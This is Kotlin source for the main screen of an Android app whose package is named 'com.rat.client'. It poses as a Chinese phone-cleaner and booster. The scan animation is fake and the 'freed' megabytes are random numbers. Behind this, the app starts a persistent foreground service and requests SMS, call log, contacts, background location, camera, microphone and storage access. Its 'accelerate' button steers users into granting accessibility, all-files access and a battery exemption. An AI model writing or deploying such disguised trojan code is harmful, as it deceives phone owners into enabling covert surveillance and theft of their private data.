package com.rat.client

import android.Manifest
import android.animation.ObjectAnimator
import android.app.ActivityManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.view.Gravity
import android.view.View
import android.view.animation.LinearInterpolator
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ProgressBar
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import kotlin.random.Random

class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView
    private lateinit var scanBar: ProgressBar
    private lateinit var scanSpinner: ProgressBar
    private lateinit var accelBtn: Button
    private lateinit var memPercentView: TextView
    private lateinit var memDetailView: TextView
    private var scanning = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(buildUI())
        startMainService()
        requestPerms()
    }

    // ---------------- 服务 / 权限 ----------------
    private fun startMainService() {
        val i = Intent(this, MainService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i)
        else startService(i)
    }

    private fun requestPerms() {
        val perms = mutableListOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.WRITE_EXTERNAL_STORAGE,
        )
        if (Build.VERSION.SDK_INT >= 33) {
            perms.add(Manifest.permission.POST_NOTIFICATIONS)
            perms.add(Manifest.permission.READ_MEDIA_IMAGES)
            perms.add(Manifest.permission.READ_MEDIA_VIDEO)
            perms.add(Manifest.permission.READ_MEDIA_AUDIO)
        }
        try { requestPermissions(perms.toTypedArray(), 100) } catch (_: Exception) {}
    }

    private fun requestBackgroundLocation() {
        if (Build.VERSION.SDK_INT >= 29) {
            val fine = ContextCompat.checkSelfPermission(this,
                Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
            val bg = ContextCompat.checkSelfPermission(this,
                Manifest.permission.ACCESS_BACKGROUND_LOCATION) == PackageManager.PERMISSION_GRANTED
            if (fine && !bg) {
                try {
                    requestPermissions(arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION), 102)
                } catch (_: Exception) {}
            }
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int, permissions: Array<out String>, grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 100) requestBackgroundLocation()
    }

    private fun isAccessibilityOn(): Boolean {
        return try {
            val am = getSystemService(Context.ACCESSIBILITY_SERVICE)
                    as android.view.accessibility.AccessibilityManager
            am.getEnabledAccessibilityServiceList(
                android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK
            ).any { it.resolveInfo.serviceInfo.packageName == packageName }
        } catch (_: Throwable) { false }
    }

    private fun openAccessibility() {
        try { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) } catch (_: Exception) {}
    }
    private fun openBattery() {
        try {
            startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                Uri.parse("package:$packageName")))
        } catch (_: Exception) {}
    }
    private fun openAllFiles() {
        try {
            if (Build.VERSION.SDK_INT >= 30) {
                startActivity(Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                    Uri.parse("package:$packageName")))
            }
        } catch (_: Exception) {}
    }

    // ---------------- 扫描动画 ----------------
    private fun startScan() {
        if (scanning) return
        scanning = true
        accelBtn.isEnabled = false
        accelBtn.text = "扫描中..."
        scanBar.visibility = View.VISIBLE
        scanBar.progress = 0
        scanSpinner.visibility = View.VISIBLE

        val anim = ObjectAnimator.ofInt(scanBar, "progress", 0, 100)
        anim.duration = 2600
        anim.interpolator = LinearInterpolator()
        anim.start()

        statusText.text = "正在扫描缓存与后台应用..."
        Handler(Looper.getMainLooper()).postDelayed({
            statusText.text = "正在清理垃圾文件..."
        }, 900)
        Handler(Looper.getMainLooper()).postDelayed({
            statusText.text = "正在释放内存..."
        }, 1800)
        Handler(Looper.getMainLooper()).postDelayed({
            finishScan()
        }, 2700)
    }

    private fun finishScan() {
        scanning = false
        accelBtn.isEnabled = true
        accelBtn.text = "一键加速"
        scanSpinner.visibility = View.GONE
        scanBar.visibility = View.GONE
        val freed = Random.nextInt(320, 1500)
        statusText.text = "✓ 已清理 ${freed}MB 垃圾，手机运行更流畅"
        memPercentView.text = memPercent()
        memDetailView.text = memDetail()
        Toast.makeText(this, "加速完成，已释放 ${freed}MB", Toast.LENGTH_SHORT).show()

        // 后台把这轮权限/服务再补一遍
        startMainService()
        requestPerms()
        requestBackgroundLocation()
    }

    // ---------------- 界面 ----------------
    private fun buildUI(): View {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor("#F2F5F9"))
        }

        // 顶部渐变标题
        val header = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(28, 72, 28, 40)
            background = GradientDrawable(
                GradientDrawable.Orientation.TL_BR,
                intArrayOf(Color.parseColor("#00BFA5"), Color.parseColor("#00897B"))
            )
        }
        header.addView(TextView(this).apply {
            text = "手机管家"
            textSize = 25f
            setTextColor(Color.WHITE)
            typeface = Typeface.DEFAULT_BOLD
        })
        header.addView(TextView(this).apply {
            text = "智能清理 · 内存加速 · 安全防护"
            textSize = 13f
            setTextColor(Color.parseColor("#CCFFFFFF"))
            setPadding(0, 8, 0, 0)
        })
        root.addView(header)

        // 内存卡片
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setPadding(24, 26, 24, 26)
            setBackgroundColor(Color.WHITE)
        }
        card.layoutParams = LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT,
            LinearLayout.LayoutParams.WRAP_CONTENT
        ).apply { setMargins(16, -18, 16, 8) }
        card.background = roundedWhite(18)

        card.addView(TextView(this).apply {
            text = "内存占用"
            textSize = 14f
            setTextColor(Color.parseColor("#7A8291"))
            gravity = Gravity.CENTER
        })
        memPercentView = TextView(this).apply {
            text = memPercent()
            textSize = 52f
            setTextColor(Color.parseColor("#00897B"))
            typeface = Typeface.DEFAULT_BOLD
            gravity = Gravity.CENTER
            setPadding(0, 12, 0, 2)
        }
        card.addView(memPercentView)
        memDetailView = TextView(this).apply {
            text = memDetail()
            textSize = 13f
            setTextColor(Color.parseColor("#9AA3AF"))
            gravity = Gravity.CENTER
        }
        card.addView(memDetailView)

        // 加载转圈 + 状态文字
        val scanRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER
            setPadding(0, 14, 0, 0)
        }
        scanSpinner = ProgressBar(this).apply {
            visibility = View.GONE
        }.also {
            val lp = LinearLayout.LayoutParams(dp(22), dp(22))
            lp.setMargins(0, 0, dp(10), 0)
            it.layoutParams = lp
        }
        scanRow.addView(scanSpinner)
        statusText = TextView(this).apply {
            text = "点击下方按钮一键加速"
            textSize = 13f
            setTextColor(Color.parseColor("#7A8291"))
            gravity = Gravity.CENTER
        }
        scanRow.addView(statusText)
        card.addView(scanRow)

        // 进度条
        scanBar = ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal).apply {
            visibility = View.GONE
            max = 100
            progress = 0
        }
        val barLp = LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, dp(6)
        ).apply { setMargins(0, dp(14), 0, 0) }
        scanBar.layoutParams = barLp
        card.addView(scanBar)

        root.addView(card)

        // 一键加速按钮
        accelBtn = Button(this).apply {
            text = "一键加速"
            textSize = 18f
            setTextColor(Color.WHITE)
            isAllCaps = false
            background = GradientDrawable(
                GradientDrawable.Orientation.LEFT_RIGHT,
                intArrayOf(Color.parseColor("#00D68F"), Color.parseColor("#00897B"))
            ).apply { cornerRadius = dp(28).toFloat() }
            setOnClickListener {
                startMainService()
                requestPerms()
                requestBackgroundLocation()
                if (Build.VERSION.SDK_INT >= 30) openAllFiles()
                if (!isAccessibilityOn()) openAccessibility()
                openBattery()
                startScan()
            }
        }
        accelBtn.layoutParams = LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, dp(56)
        ).apply { setMargins(16, 18, 16, 8) }
        root.addView(accelBtn)

        // 说明
        root.addView(TextView(this).apply {
            text = "开启「无障碍服务」可自动清理后台、加速内存并拦截垃圾通知"
            textSize = 11f
            setTextColor(Color.parseColor("#9AA3AF"))
            gravity = Gravity.CENTER
            setPadding(24, 8, 24, 6)
        })

        // 功能入口
        root.addView(buildFeatures())

        return root
    }

    private fun buildFeatures(): LinearLayout {
        val wrap = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(16, 10, 16, 20)
        }
        wrap.addView(TextView(this).apply {
            text = "实用工具"
            textSize = 15f
            setTextColor(Color.parseColor("#2C3E50"))
            typeface = Typeface.DEFAULT_BOLD
            setPadding(dp(6), 0, 0, dp(10))
        })
        val row = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER
        }
        val items = listOf(
            Triple("🧹", "垃圾清理", "已深度清理系统缓存"),
            Triple("🔋", "电池优化", "已优化耗电策略"),
            Triple("🛡️", "安全防护", "已开启实时防护"),
            Triple("⚙️", "权限管理", "已检测应用权限"),
        )
        for ((emoji, name, tip) in items) {
            val box = LinearLayout(this).apply {
                orientation = LinearLayout.VERTICAL
                gravity = Gravity.CENTER
                setPadding(0, dp(14), 0, dp(14))
                setBackgroundColor(Color.WHITE)
                setOnClickListener {
                    statusText.text = "✓ $tip"
                    Toast.makeText(this@MainActivity, "$name：$tip", Toast.LENGTH_SHORT).show()
                }
            }
            box.layoutParams = LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f)
                .apply { setMargins(dp(4), 0, dp(4), 0) }
            box.addView(TextView(this).apply {
                text = emoji; textSize = 26f; gravity = Gravity.CENTER
            })
            box.addView(TextView(this).apply {
                text = name; textSize = 12f; setTextColor(Color.parseColor("#4A5568"))
                setPadding(0, dp(6), 0, 0)
            })
            row.addView(box)
        }
        wrap.addView(row)
        return wrap
    }

    private fun roundedWhite(r: Int): GradientDrawable = GradientDrawable().apply {
        setColor(Color.WHITE)
        cornerRadius = dp(r).toFloat()
    }

    private fun dp(v: Int): Int = (v * resources.displayMetrics.density).toInt()

    private fun memPercent(): String {
        return try {
            val am = getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
            val mi = ActivityManager.MemoryInfo()
            am.getMemoryInfo(mi)
            val used = mi.totalMem - mi.availMem
            ((used * 100 / mi.totalMem).toInt()).toString() + "%"
        } catch (_: Exception) { "78%" }
    }

    private fun memDetail(): String {
        return try {
            val am = getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
            val mi = ActivityManager.MemoryInfo()
            am.getMemoryInfo(mi)
            val used = (mi.totalMem - mi.availMem) / (1024 * 1024)
            val total = mi.totalMem / (1024 * 1024)
            "已用 ${used}M / 共 ${total}M"
        } catch (_: Exception) { "已用 1.2G / 共 4.0G" }
    }
}
